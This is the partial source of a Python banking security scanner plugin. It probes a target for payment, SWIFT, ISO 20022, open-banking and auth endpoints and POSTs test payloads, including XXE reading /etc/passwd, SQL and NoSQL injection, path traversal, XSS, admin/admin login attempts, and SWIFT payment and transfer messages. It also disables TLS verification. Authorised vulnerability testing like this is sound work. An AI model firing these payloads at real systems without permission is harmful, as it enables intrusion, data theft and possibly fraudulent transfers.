#!/usr/bin/env python3
"""
Alfannan Banking Security Scanner - Multi-language plugin
Comprehensive banking vulnerability testing in Python
Integrates with Go framework via JSON stdout protocol
"""
import sys
import json
import re
import urllib.parse
import urllib.request
import urllib.error
import ssl
import time
import random
import hashlib
import xml.etree.ElementTree as ET
from typing import Dict, List, Optional, Tuple
from datetime import datetime

ssl._create_default_https_context = ssl._create_unverified_context

results = {
    "banking_endpoints": [],
    "pci_compliance": [],
    "swift_security": [],
    "iso20022_security": [],
    "open_banking": [],
    "core_banking": [],
    "transfer_security": [],
    "fraud_detection": [],
    "card_security": [],
    "tokenization": [],
    "loan_security": [],
    "forex_security": [],
    "enterprise_auth": [],
    "cloud_metadata": [],
    "api_gateway": [],
    "rate_limiting": [],
    "encryption_audit": [],
    "supply_chain": [],
}

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0) Mobile/15E148",
]

def random_ua() -> str:
    return random.choice(USER_AGENTS)

def make_request(url: str, method: str = "GET", body: str = None,
                 headers: dict = None, timeout: int = 10) -> Tuple[Optional[int], Optional[str], Optional[dict]]:
    try:
        req = urllib.request.Request(url, data=body.encode() if body else None, method=method)
        req.add_header("User-Agent", random_ua())
        req.add_header("Accept", "application/json, */*")
        if headers:
            for k, v in headers.items():
                req.add_header(k, v)
        resp = urllib.request.urlopen(req, timeout=timeout)
        resp_body = resp.read().decode("utf-8", errors="ignore")
        resp_headers = dict(resp.headers)
        return resp.status, resp_body, resp_headers
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="ignore"), dict(e.headers)
    except Exception:
        return None, None, None

def add_vuln(category: str, endpoint: str, vuln_type: str, detail: str,
             severity: str, ref: str = ""):
    results[category].append({
        "endpoint": endpoint,
        "type": vuln_type,
        "detail": detail,
        "severity": severity,
        "ref": ref,
        "detected_by": "python_banking_plugin",
        "timestamp": datetime.utcnow().isoformat(),
    })

# ====== 1. BANKING ENDPOINT DISCOVERY ======

BANKING_PATHS = [
    "/api/banking", "/api/v1/banking", "/api/v2/banking",
    "/api/transfer", "/api/v1/transfer", "/api/wire",
    "/api/payment", "/api/v1/payment", "/api/payments",
    "/api/swift", "/api/swift/mt103", "/api/swift/mt202",
    "/api/sepa", "/api/ach", "/api/rtp", "/api/fednow",
    "/api/target2", "/api/chaps", "/api/iban",
    "/api/account", "/api/accounts", "/api/v1/accounts",
    "/api/balance", "/api/balances", "/api/statement",
    "/api/transactions", "/api/v1/transactions",
    "/api/reconciliation", "/api/settlement",
    "/api/clearing", "/api/batch",
    "/api/compliance", "/api/aml", "/api/kyc",
    "/api/sanctions", "/api/ofac", "/api/fraud",
    "/api/limit", "/api/overdraft", "/api/loan",
    "/api/credit", "/api/debit", "/api/card",
    "/api/cards", "/api/v1/cards", "/api/issuing",
    "/api/acquiring", "/api/merchant",
    "/api/pci", "/api/pci-dss", "/api/3ds",
    "/api/openbanking", "/api/psd2", "/api/consent",
    "/api/account-info", "/api/payment-initiation",
    "/api/confirmation-of-funds",
    "/api/tokenization", "/api/card-token",
    "/api/currency-exchange", "/api/forex",
    "/api/interest-rate", "/api/lending",
    "/api/mortgage", "/api/line-of-credit",
    "/api/treasury", "/api/liquidity",
    "/api/counterparty", "/api/nostro", "/api/vostro",
    "/api/chargeback", "/api/dispute", "/api/refund",
    "/api/recurring", "/api/subscription",
    "/api/customer", "/api/customers",
    "/api/user", "/api/users", "/api/profile",
    "/api/auth", "/api/login", "/api/register",
    "/api/forgot-password", "/api/reset-password",
    "/api/2fa", "/api/mfa", "/api/otp",
    "/.well-known/openid-configuration",
    "/.well-known/oauth-authorization-server",
    "/.well-known/security.txt",
    "/api/health", "/api/status", "/api/metrics",
    "/api/docs", "/api/swagger", "/api/openapi",
    "/api/graphql", "/api/v1/graphql",
]

def scan_banking_endpoints(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in BANKING_PATHS:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if status is None:
            continue
        if status == 200:
            sev = "high"
            vtype = "banking_endpoint_exposed"
            detail = f"Banking endpoint accessible: {path}"
            if body and is_sensitive_data(body):
                sev = "critical"
                vtype = "banking_sensitive_data_exposed"
                detail += " [SENSITIVE DATA FOUND]"
            if body and ("pan" in body.lower() or "card_number" in body.lower()):
                sev = "critical"
                vtype = "banking_pan_exposure"
            add_vuln("banking_endpoints", url, vtype, detail, sev)
        elif is_verbose_error(body):
            add_vuln("banking_endpoints", url, "banking_verbose_error",
                     f"Verbose error at {path}: {body[:200]}", "medium")

def is_sensitive_data(body: str) -> bool:
    if not body:
        return False
    patterns = [
        r"(?i)(?:password|passwd|secret|token|api[_-]?key)", r"(?i)(?:ssn|social_security|national_id)",
        r"(?i)(?:credit_card|cc_number|pan|cvv|cvc)", r"(?i)(?:iban|swift|bic|routing_number)",
        r"(?i)(?:private_key|rsa|dsa|ecdsa|BEGIN (?:RSA|DSA|EC) PRIVATE KEY)",
        r"(?i)(?:jwt|bearer|access_token|refresh_token)", r"(?i)(?:balance|account_number)",
        r"(?i)(?:mfa|2fa|otp|totp|secret_code)",
    ]
    return any(re.search(p, body) for p in patterns)

def is_verbose_error(body: Optional[str]) -> bool:
    if not body:
        return False
    patterns = [r"(?i)(?:stack trace|traceback|exception|error|warning|notice|fatal)",
                r"(?i)(?:sql syntax|mysql|ora-\d+|postgresql|sqlite)",
                r"(?i)(?:file not found|permission denied|access denied|forbidden)",
                r"(?i)(?:php error|php warning|undefined index|undefined variable)"]
    return any(re.search(p, body) for p in patterns)

def matches_regex(text: str, pattern: str) -> bool:
    return bool(re.search(pattern, text)) if text else False

# ====== 2. PCI COMPLIANCE ======

def scan_pci_compliance(target: str, timeout: int = 10):
    base = target.rstrip("/")
    pci_paths = [
        "/api/cards", "/api/payment/cards", "/api/v1/cards",
        "/api/credit-cards", "/api/pci", "/api/pci-dss",
        "/api/tokens", "/api/payment/tokens",
        "/api/card/data", "/api/payment/methods",
        "/api/card-token", "/api/tokenization",
        "/api/issuing", "/api/authorization",
        "/api/capture", "/api/refund",
    ]
    for path in pci_paths:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if status != 200 or not body:
            continue
        if re.search(r"\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|6011[0-9]{12}|3(?:0[0-5]|[68][0-9])[0-9]{11})\b", body):
            add_vuln("pci_compliance", url, "pci_full_pan_exposure",
                     "Full unmasked PAN (credit card number) exposed - PCI-DSS violation",
                     "critical", "PCI-DSS 3.2, 3.3, 3.4 - PAN must be masked/truncated/tokenized")
        if re.search(r"(?i)(?:cvv|cvc|security_code|cid|card_verification)", body):
            add_vuln("pci_compliance", url, "pci_cvv_exposure",
                     "CVV/CVC security code exposed - violates PCI-DSS",
                     "critical", "PCI-DSS 3.2 - CVV must never be stored post-authorization")
        if re.search(r"(?i)(?:track|track2|track_data|track1)", body):
            add_vuln("pci_compliance", url, "pci_track_data_exposure",
                     "Card magnetic stripe track data exposed - PCI-DSS violation",
                     "critical", "PCI-DSS 3.2 - Track data must never be stored")
        if re.search(r"(?i)(?:pin|pin_block|pin_data|encrypted_pin)", body):
            add_vuln("pci_compliance", url, "pci_pin_exposure",
                     "PIN data potentially exposed - PCI-DSS violation",
                     "critical", "PCI-DSS 3.2, 4.1 - PIN must be encrypted")

    for path in ["/", "/api/health", "/api/status", "/api/compliance"]:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if headers:
            if not headers.get("Strict-Transport-Security"):
                add_vuln("pci_compliance", url, "pci_no_hsts",
                         "Missing HSTS header - PCI-DSS 4.1 requires encryption in transit",
                         "medium", "PCI-DSS 4.1")
            if headers.get("X-Content-Type-Options") != "nosniff":
                add_vuln("pci_compliance", url, "pci_no_xcto",
                         "Missing X-Content-Type-Options header", "low")
            csp = headers.get("Content-Security-Policy", "")
            if csp and "frame-ancestors" not in csp:
                add_vuln("pci_compliance", url, "pci_no_frame_ancestors",
                         "CSP missing frame-ancestors directive - clickjacking risk", "medium")

# ====== 3. SWIFT SECURITY ======

SWIFT_PATHS = [
    "/api/swift", "/api/swift/mt103", "/api/swift/mt202",
    "/api/swift/mt199", "/api/swift/mt900", "/api/swift/mt910",
    "/api/swift/mt950", "/api/swift/mt292", "/api/swift/mt295",
    "/api/swift/mt299", "/api/swift/mt320", "/api/swift/mt330",
    "/api/swift/mt340", "/api/swift/mt350", "/api/swift/mt360",
    "/api/swift/mt370", "/api/swift/mt380", "/api/swift/mt390",
    "/api/swift/mt400", "/api/swift/mt410", "/api/swift/mt412",
    "/api/swift/mt416", "/api/swift/mt420", "/api/swift/mt422",
    "/api/swift/mt430", "/api/swift/mt450", "/api/swift/mt455",
    "/api/swift/mt456", "/api/swift/mt460", "/api/swift/mt465",
    "/api/swift/mt470", "/api/swift/mt472", "/api/swift/mt490",
    "/api/swift/mt491", "/api/swift/mt492", "/api/swift/mt495",
    "/api/swift/mt496", "/api/swift/mt497", "/api/swift/mt498",
    "/api/swift/mt499", "/api/swift/mt500", "/api/swift/mt502",
    "/api/swift/mt505", "/api/swift/mt508", "/api/swift/mt510",
    "/api/swift/mt513", "/api/swift/mt514", "/api/swift/mt515",
    "/api/swift/mt516", "/api/swift/mt517", "/api/swift/mt518",
    "/api/swift/mt519", "/api/swift/mt520", "/api/swift/mt527",
    "/api/swift/mt530", "/api/swift/mt535", "/api/swift/mt536",
    "/api/swift/mt537", "/api/swift/mt538", "/api/swift/mt540",
    "/api/swift/mt541", "/api/swift/mt542", "/api/swift/mt543",
    "/api/swift/mt544", "/api/swift/mt545", "/api/swift/mt546",
    "/api/swift/mt547", "/api/swift/mt548", "/api/swift/mt549",
    "/api/swift/mt550", "/api/swift/mt555", "/api/swift/mt558",
    "/api/swift/mt559", "/api/swift/mt560", "/api/swift/mt561",
    "/api/swift/mt562", "/api/swift/mt563", "/api/swift/mt564",
    "/api/swift/mt565", "/api/swift/mt566", "/api/swift/mt567",
    "/api/swift/mt568", "/api/swift/mt569", "/api/swift/mt570",
    "/api/swift/mt571", "/api/swift/mt572", "/api/swift/mt573",
    "/api/swift/mt574", "/api/swift/mt575", "/api/swift/mt576",
    "/api/swift/mt577", "/api/swift/mt578", "/api/swift/mt579",
    "/api/swift/mt580", "/api/swift/mt581", "/api/swift/mt582",
    "/api/swift/mt590", "/api/swift/mt591", "/api/swift/mt592",
    "/api/swift/mt595", "/api/swift/mt596", "/api/swift/mt598",
    "/api/swift/mt599", "/api/swift/message", "/api/swift/validation",
    "/api/swift/ack", "/api/swift/nak", "/api/swift/gpi",
    "/api/swift/gpi-tracking",
]

def scan_swift_security(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in SWIFT_PATHS:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if status == 200:
            add_vuln("swift_security", url, "swift_endpoint_exposed",
                     f"SWIFT endpoint accessible: {path}", "critical",
                     "SWIFT CSCF 1.1, 2.1 - Endpoint access control")
        # Test SWIFT message injection
        if "mt" in path or "message" in path or "gpi" in path:
            swift_payloads = [
                ('{"sender":"BANKXXX","receiver":"BANKYYY","type":"mt103",'
                 '"fields":{"32A":"231010USD100000,","50K":"/12345678","59":"/87654321"}}',
                 "swift_mt103_injection", "SWIFT MT103 payment message accepted without validation", "critical"),
                ('{"sender":"BANKXXX","receiver":"BANKYYY","type":"mt202",'
                 '"fields":{"32A":"231010USD100000,","58A":"BANKYYYAXXX","56A":"BANKZZZAXXX"}}',
                 "swift_mt202_injection", "SWIFT MT202 (FI transfer) accepted without auth", "critical"),
                ('{"sender":"BANKXXX","receiver":"BANKYYY","type":"mt199",'
                 '"fields":{"77E":"/INTR/. This is a test payment"}}',
                 "swift_mt199_injection", "SWIFT MT199 free format message injection", "high"),
                ('{"sender":"BANKXXX","receiver":"BANKYYY","type":"mt103",'
                 '"fields":{"32A":"231010USD999999999,","50K":"/INVALID","59":"/FAKE"}}',
                 "swift_no_amount_limit", "SWIFT with excessive amount (no AML check)", "critical"),
            ]
            for payload, vtype, detail, sev in swift_payloads:
                s, b, _ = make_request(url, method="POST", body=payload,
                                       headers={"Content-Type": "application/json"},
                                       timeout=timeout)
                if s == 200 and b and "error" not in b.lower() and "invalid" not in b.lower():
                    add_vuln("swift_security", url, vtype, detail, sev,
                             "SWIFT CSCF 3.1, 4.1 - Message validation")

# ====== 4. ISO 20022 SECURITY ======

ISO20022_PATHS = [
    "/api/iso20022", "/api/pacs.002", "/api/pacs.003",
    "/api/pacs.004", "/api/pacs.007", "/api/pacs.008",
    "/api/pacs.009", "/api/pacs.010", "/api/pacs.028",
    "/api/camt.002", "/api/camt.003", "/api/camt.004",
    "/api/camt.005", "/api/camt.006", "/api/camt.007",
    "/api/camt.008", "/api/camt.009", "/api/camt.010",
    "/api/camt.011", "/api/camt.012", "/api/camt.015",
    "/api/camt.016", "/api/camt.017", "/api/camt.018",
    "/api/camt.019", "/api/camt.020", "/api/camt.021",
    "/api/camt.022", "/api/camt.023", "/api/camt.024",
    "/api/camt.025", "/api/camt.026", "/api/camt.027",
    "/api/camt.028", "/api/camt.029", "/api/camt.030",
    "/api/camt.031", "/api/camt.032", "/api/camt.033",
    "/api/camt.034", "/api/camt.035", "/api/camt.036",
    "/api/camt.037", "/api/camt.038", "/api/camt.039",
    "/api/camt.040", "/api/camt.041", "/api/camt.042",
    "/api/camt.043", "/api/camt.044", "/api/camt.045",
    "/api/camt.046", "/api/camt.047", "/api/camt.048",
    "/api/camt.049", "/api/camt.050", "/api/camt.051",
    "/api/camt.052", "/api/camt.053", "/api/camt.054",
    "/api/camt.055", "/api/camt.056", "/api/camt.057",
    "/api/camt.058", "/api/camt.059", "/api/camt.060",
    "/api/camt.087", "/api/camt.088", "/api/camt.089",
    "/api/head.001", "/api/admi.002", "/api/admi.004",
    "/api/acmt.002", "/api/acmt.003", "/api/acmt.005",
    "/api/sepa/credit-transfer", "/api/sepa/direct-debit",
    "/api/sepa/instant-payment", "/api/sepa/sct",
    "/api/sepa/sdd", "/api/sepa/sct-inst",
    "/api/rtp", "/api/rtp/remittance",
    "/api/fednow", "/api/fednow/transfer",
    "/api/target2", "/api/t2", "/api/tips",
]

def scan_iso20022_security(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in ISO20022_PATHS:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if status != 200:
            continue
        sev = "critical" if any(p in path for p in ["pacs", "sepa", "rtp", "fednow", "target2"]) else "high"
        add_vuln("iso20022_security", url, "iso20022_endpoint_exposed",
                 f"ISO 20022 endpoint accessible: {path}", sev)

        if body and is_sensitive_data(body):
            add_vuln("iso20022_security", url, "iso20022_sensitive_data",
                     f"Sensitive data in ISO 20022 response: {path}", "critical")

        # Test ISO 20022 XML injection
        xml_payloads = [
            ('<?xml version="1.0" encoding="UTF-8"?><Document xmlns="urn:iso:std:iso:20022:tech:xsd:pacs.008.001.08"><FIToFICstmrCdtTrf><GrpHdr><MsgId>TEST001</MsgId><NbOfTxs>1</NbOfTxs><SttlmInf><SttlmMtd>CLRG</SttlmMtd></SttlmInf></GrpHdr></FIToFICstmrCdtTrf></Document>',
             "iso20022_xml_injection", "ISO 20022 XML payment accepted without validation"),
            ('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Document>&xxe;</Document>',
             "iso20022_xxe", "ISO 20022 XML External Entity (XXE) injection - file read"),
        ]
        for xml_payload, vtype, detail in xml_payloads:
            s, b, _ = make_request(url, method="POST", body=xml_payload,
                                   headers={"Content-Type": "application/xml"},
                                   timeout=timeout)
            if s == 200 and b and "error" not in b.lower():
                add_vuln("iso20022_security", url, vtype, detail, "critical")

# ====== 5. OPEN BANKING / PSD2 ======

OPEN_BANKING_PATHS = [
    "/open-banking", "/openbanking", "/psd2",
    "/api/open-banking", "/api/psd2",
    "/api/account-requests", "/api/accounts",
    "/api/balances", "/api/transactions",
    "/api/beneficiaries", "/api/direct-debits",
    "/api/standing-orders", "/api/products",
    "/api/offers", "/api/party",
    "/api/scheduled-payments", "/api/statements",
    "/api/consents", "/api/confirmation-of-funds",
    "/api/cof", "/api/event-subscriptions",
    "/api/file-payments", "/api/domestic-payments",
    "/api/domestic-scheduled-payments",
    "/api/domestic-standing-orders",
    "/api/international-payments",
    "/api/international-scheduled-payments",
    "/api/international-standing-orders",
    "/api/payment-details",
    "/.well-known/openid-configuration",
    "/.well-known/oauth-authorization-server",
]

def scan_open_banking(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in OPEN_BANKING_PATHS:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if status != 200:
            continue
        sev = "high"
        vtype = "open_banking_endpoint_exposed"

        if "openid-configuration" in path or "oauth-authorization-server" in path:
            sev = "medium"
            vtype = "open_banking_wellknown_exposed"
            if body:
                if "RS256" in body and "RS384" not in body and "RS512" not in body:
                    add_vuln("open_banking", url, "open_banking_weak_signing",
                             "OpenBanking uses RS256 only - algorithm confusion risk",
                             "medium", "PSD2 SCA - Secure signing required")

        if "consent" in path or "account-request" in path:
            sev = "critical"
            vtype = "open_banking_consent_exposed"
            consent_tests = [
                ('{"Data":{"Permissions":["ReadAccountsDetail","ReadBalances","ReadTransactionsDetail"]},"Risk":{}}',
                 "open_banking_excessive_permissions", "Consent with excessive permissions", "critical"),
                ('{"Data":{"Permissions":["ReadAccountsDetail"],"ExpirationDateTime":"2099-12-31T23:59:59Z"},"Risk":{}}',
                 "open_banking_no_expiry", "Consent without expiry", "high"),
                ('{}', "open_banking_empty_consent", "Empty consent accepted", "high"),
            ]
            for cbody, ct, cd, cs in consent_tests:
                s, b, _ = make_request(url, method="POST", body=cbody,
                                       headers={"Content-Type": "application/json"},
                                       timeout=timeout)
                if s in (200, 201):
                    add_vuln("open_banking", url, ct, cd, cs, "PSD2 SCA - Consent management")

        if "accounts" in path and "account-request" not in path and "account-info" not in path:
            add_vuln("open_banking", url, "open_banking_account_data",
                     f"Account data endpoint: {path}", "critical", "PSD2 AISP")

        if "payment" in path and "payment-details" not in path and "scheduled-payments" not in path:
            add_vuln("open_banking", url, "open_banking_payment_initiation",
                     f"Payment initiation endpoint: {path}", "critical", "PSD2 PISP")

        add_vuln("open_banking", url, vtype,
                 f"Open Banking endpoint: {path} ({status})", sev, "PSD2 - Open Banking API")

# ====== 6. CORE BANKING SYSTEMS ======

CORE_BANKING_PATHS = [
    "/t24", "/T24", "/temenos", "/Temenos",
    "/finacle", "/Finacle", "/flexcube", "/Flexcube",
    "/silverlake", "/Silverlake", "/corebanking",
    "/cbs", "/mambu", "/thoughtmachine",
    "/nucleus", "/bankpoint", "/core-banking",
    "/api/t24", "/api/temenos", "/api/finacle",
    "/api/flexcube", "/api/silverlake",
    "/api/core-banking", "/api/cbs",
]

def scan_core_banking(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in CORE_BANKING_PATHS:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if status != 200 or not body:
            continue
        add_vuln("core_banking", url, "core_banking_exposed",
                 f"Core banking system accessible: {path}", "critical")
        if "login" in body.lower():
            add_vuln("core_banking", url, "core_banking_login_exposed",
                     f"Core banking login page: {path}", "critical")
        if "admin" in body.lower():
            add_vuln("core_banking", url, "core_banking_admin_exposed",
                     f"Core banking admin interface: {path}", "critical")
        if is_sensitive_data(body):
            add_vuln("core_banking", url, "core_banking_data_leak",
                     f"Data leak from core banking: {path}", "critical")

# ====== 7. TRANSFER SECURITY ======

TRANSFER_ENDPOINTS = [
    "/api/transfer", "/api/wire", "/api/payment",
    "/api/ach", "/api/sepa", "/api/batch/payment",
    "/api/rtp", "/api/fednow", "/api/chaps",
    "/api/domestic-payments", "/api/international-payments",
    "/api/sepa/credit-transfer", "/api/sepa/instant-payment",
    "/api/swift/mt103", "/api/swift/mt202",
]

def scan_transfer_security(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for ep in TRANSFER_ENDPOINTS:
        url = base + ep
        # Check no-auth access
        s, b, _ = make_request(url, method="POST", body='{"test":true}',
                               headers={"Content-Type": "application/json"},
                               timeout=timeout)
        if s and s not in (401, 403):
            add_vuln("transfer_security", url, "transfer_no_auth",
                     f"Transfer endpoint accessible without auth ({s})",
                     "critical", "PCI-DSS 7.1, 8.1 - Access control")

        # Business logic tests
        transfer_tests = [
            ('{"from":"ACC001","to":"ACC001","amount":1000,"currency":"USD"}',
             "transfer_to_self", "Transfer from/to same account accepted", "high"),
            ('{"from":"ACC001","to":"ACC002","amount":-1000,"currency":"USD"}',
             "transfer_negative", "Negative amount transfer accepted", "critical"),
            ('{"from":"ACC001","to":"ACC002","amount":0,"currency":"USD"}',
             "transfer_zero", "Zero amount transfer accepted", "medium"),
            ('{"from":"ACC001","to":"ACC002","amount":0.001,"currency":"USD"}',
             "transfer_rounding", "Sub-cent transfer (rounding attack)", "high"),
            ('{"from":"ACC001","to":"ACC002","amount":999999999999,"currency":"USD"}',
             "transfer_excessive", "Excessive amount with no limit check", "critical"),
            ('{"from":"ACC001","to":"ACC002","amount":1000,"currency":"USD",'
             '"beneficiary":"../../../etc/passwd"}',
             "transfer_path_traversal", "Path traversal in beneficiary field", "critical"),
            ('{"from":"ACC001","to":"ACC002","amount":1000,'
             '"currency":"USD\' OR \'1\'=\'1"}',
             "transfer_sqli_currency", "SQL injection in currency field", "critical"),
            ('{"from":"ACC001","to":"ACC002","amount":{"$gt":0},"currency":"USD"}',
             "transfer_nosql", "NoSQL injection in amount field", "critical"),
            ('[{"from":"ACC001","to":"ACC002","amount":1000,"currency":"USD"},'
             '{"from":"ACC001","to":"ACC003","amount":1000,"currency":"USD"}]',
             "transfer_batch", "Batch transfer without batch-level controls", "high"),
            ('{"from":"ACC001","to":"ACC002","amount":1000,"currency":"USD",'
             '"approver":"<script>alert(1)</script>"}',
             "transfer_stored_xss", "Stored XSS in approver field", "high"),
        ]
        for tbody, vtype, detail, sev in transfer_tests:
            s, b, _ = make_request(url, method="POST", body=tbody,
                                   headers={"Content-Type": "application/json"},
                                   timeout=timeout)
            if s == 200:
                add_vuln("transfer_security", url, vtype, detail, sev)

# ====== 8. FRAUD DETECTION BYPASS ======

FRAUD_PATHS = [
    "/api/fraud", "/api/fraud-detection",
    "/api/transaction-monitoring",
    "/api/aml", "/api/sanctions",
    "/api/ofac", "/api/pep",
    "/api/adverse-media", "/api/sanctions-screening",
]

def scan_fraud_detection(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in FRAUD_PATHS:
        url = base + path
        bypass_tests = [
            ('{"amount":1000000,"currency":"USD","sender":"OFAC-SANCTIONED-ENTITY",'
             '"receiver":"account123"}',
             "fraud_sanctions_bypass", "Sanctions screening bypassed - OFAC entity", "critical"),
            ('{"amount":9999.99,"currency":"USD","sender":"normal","receiver":"account123"}',
             "fraud_structuring", "Amount just below threshold (structuring)", "high"),
            ('{"amount":10000,"currency":"USD","sender":"pep_individual",'
             '"receiver":"account123","note":"legitimate"}',
             "fraud_pep_bypass", "PEP transaction without enhanced due diligence", "critical"),
            ('{"amount":10000,"currency":"USD","sender":"normal",'
             '"receiver":"account123","ip":"127.0.0.1"}',
             "fraud_ip_spoofing", "Transaction from localhost IP accepted", "high"),
            ('{"amount":10000,"currency":"XRP","sender":"normal",'
             '"receiver":"crypto_wallet_12345"}',
             "fraud_crypto_high_risk", "High-risk crypto without enhanced screening", "high"),
            ('{"amount":10000,"currency":"USD","sender":"normal",'
             '"receiver":"account123","userAgent":"<script>alert(1)</script>"}',
             "fraud_xss", "Stored XSS in user agent field", "high"),
        ]
        for tbody, vtype, detail, sev in bypass_tests:
            s, b, _ = make_request(url, method="POST", body=tbody,
                                   headers={"Content-Type": "application/json"},
                                   timeout=timeout)
            if s == 200:
                add_vuln("fraud_detection", url, vtype, detail, sev,
                         "PCI-DSS 6.5, 10.2 - Fraud monitoring")

# ====== 9. CARD SECURITY ======

CARD_PATHS = [
    "/api/card", "/api/cards", "/api/issuing",
    "/api/authorization", "/api/capture", "/api/refund",
    "/api/credit-cards", "/api/debit-cards",
    "/api/card-control", "/api/card-limit",
]

def scan_card_security(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in CARD_PATHS:
        url = base + path
        card_tests = [
            ('{"cardNumber":"4111111111111111","cvv":"123","expiry":"12/28","amount":1000}',
             "card_unvalidated", "Card charge with unvalidated details", "critical"),
            ('{"cardNumber":"0000000000000000","cvv":"000","expiry":"00/00","amount":1000}',
             "card_invalid", "Charge with invalid test card accepted", "critical"),
            ('{"cardNumber":"4111111111111111","cvv":"","expiry":"","amount":1000}',
             "card_empty_fields", "Charge with empty CVV/expiry", "high"),
            ('{"cardNumber":"4111111111111111","cvv":"123","expiry":"12/99","amount":0}',
             "card_zero_auth", "Zero-amount authorization (card testing)", "high"),
            ('{"cardNumber":"4111111111111111","cvv":"123","expiry":"12/28","amount":-100}',
             "card_negative", "Negative amount charge accepted", "critical"),
            ('{"cardNumber":"4111111111111111","cvv":"<script>","expiry":"12/28","amount":100}',
             "card_cvv_xss", "XSS in CVV field", "high"),
        ]
        for tbody, vtype, detail, sev in card_tests:
            s, b, _ = make_request(url, method="POST", body=tbody,
                                   headers={"Content-Type": "application/json"},
                                   timeout=timeout)
            if s == 200:
                add_vuln("card_security", url, vtype, detail, sev,
                         "PCI-DSS 6.5 - Input validation")

# ====== 10. ENTERPRISE AUTH TESTING ======

ENTERPRISE_AUTH_PATHS = [
    "/saml", "/api/saml", "/saml2", "/api/saml2",
    "/adfs", "/api/adfs", "/adfs/services/trust",
    "/ldap", "/api/ldap", "/api/ldap-auth",
    "/kerberos", "/api/kerberos",
    "/oauth", "/api/oauth", "/api/oauth2",
    "/oauth2", "/oauth/token", "/oauth/authorize",
    "/api/token", "/api/authorize",
    "/sso", "/api/sso", "/api/sso/login",
    "/openid", "/api/openid",
    "/.well-known/openid-configuration",
    "/.well-known/oauth-authorization-server",
    "/api/v1/auth", "/api/v2/auth", "/api/auth",
    "/login", "/api/login", "/signin", "/api/signin",
    "/api/authenticate", "/api/validate",
]

def scan_enterprise_auth(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in ENTERPRISE_AUTH_PATHS:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if status != 200:
            continue
        sev = "high"
        vtype = "enterprise_auth_endpoint"

        if "saml" in path.lower():
            if "EntityDescriptor" in (body or "") or "md:EntityDescriptor" in (body or ""):
                sev = "critical"
                add_vuln("enterprise_auth", url, "saml_metadata_exposed",
                         "SAML metadata XML exposed - IdP metadata disclosure", "critical")
            if "saml2:Assertion" in (body or "") or "saml:Assertion" in (body or ""):
                add_vuln("enterprise_auth", url, "saml_assertion_leak",
                         "SAML assertion leaked in response", "critical")
        if "oauth" in path.lower() or "token" in path.lower():
            if "access_token" in (body or ""):
                add_vuln("enterprise_auth", url, "oauth_token_leak",
                         "OAuth access token leaked in response", "critical")
            if "refresh_token" in (body or ""):
                add_vuln("enterprise_auth", url, "oauth_refresh_token_leak",
                         "OAuth refresh token leaked", "critical")
            # Test OAuth endpoints
            oauth_tests = [
                ('{"grant_type":"password","username":"admin","password":"admin"}',
                 "oauth_password_grant", "OAuth password grant accepted (not recommended)", "critical"),
                ('{"grant_type":"client_credentials"}',
                 "oauth_client_creds", "OAuth client credentials grant accepted", "medium"),
                ('{"grant_type":"refresh_token","refresh_token":"test"}',
                 "oauth_invalid_refresh", "OAuth with invalid refresh token accepted", "high"),
            ]
            for obody, ot, od, os in oauth_tests:
                s, b, _ = make_request(url, method="POST", body=obody,
                                       headers={"Content-Type": "application/json"},
                                       timeout=timeout)
                if s == 200 and b and "access_token" in b:
                    add_vuln("enterprise_auth", url, ot, od, os)

        if "openid-configuration" in path:
            if body:
                add_vuln("enterprise_auth", url, "openid_discovery_exposed",
                         "OpenID Connect discovery document exposed", "medium")
                if "subject_types_supported" in body:
                    st = json.loads(body).get("subject_types_supported", [])
                    if "pairwise" not in st:
                        add_vuln("enterprise_auth", url, "openid_no_pairwise_sub",
                                 "OpenID provider doesn't support pairwise subject", "medium")

        add_vuln("enterprise_auth", url, vtype,
                 f"Enterprise auth endpoint: {path} ({status})", sev)

# ====== 11. CLOUD METADATA TESTING ======

CLOUD_METADATA_PATHS = [
    "/api/cloud", "/api/cloud/metadata",
    "/api/aws", "/api/gcp", "/api/azure",
    "/api/metadata", "/api/v1/metadata",
    "/api/env", "/api/environment",
    "/api/config", "/api/configuration",
    "/api/credentials", "/api/secrets",
    "/api/vault", "/api/secret",
    "/api/s3", "/api/storage", "/api/blob",
    "/api/function", "/api/lambda",
]

def scan_cloud_metadata(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in CLOUD_METADATA_PATHS:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if status != 200 or not body:
            continue
        cloud_indicators = {
            "aws": ["aws", "amazon", "s3", "ec2", "iam", "lambda"],
            "gcp": ["gcp", "google", "gcloud", "compute", "storage.googleapis"],
            "azure": ["azure", "microsoft", "blob.core", "windows.net"],
        }
        body_lower = body.lower()
        for provider, indicators in cloud_indicators.items():
            if any(i in body_lower for i in indicators):
                add_vuln("cloud_metadata", url, f"cloud_{provider}_metadata",
                         f"Cloud ({provider}) metadata/config exposed: {path}",
                         "critical")
                break

# ====== 12. API GATEWAY TESTING ======

API_GATEWAY_PATHS = [
    "/api", "/api/v1", "/api/v2", "/api/v3",
    "/graphql", "/api/graphql", "/api/v1/graphql",
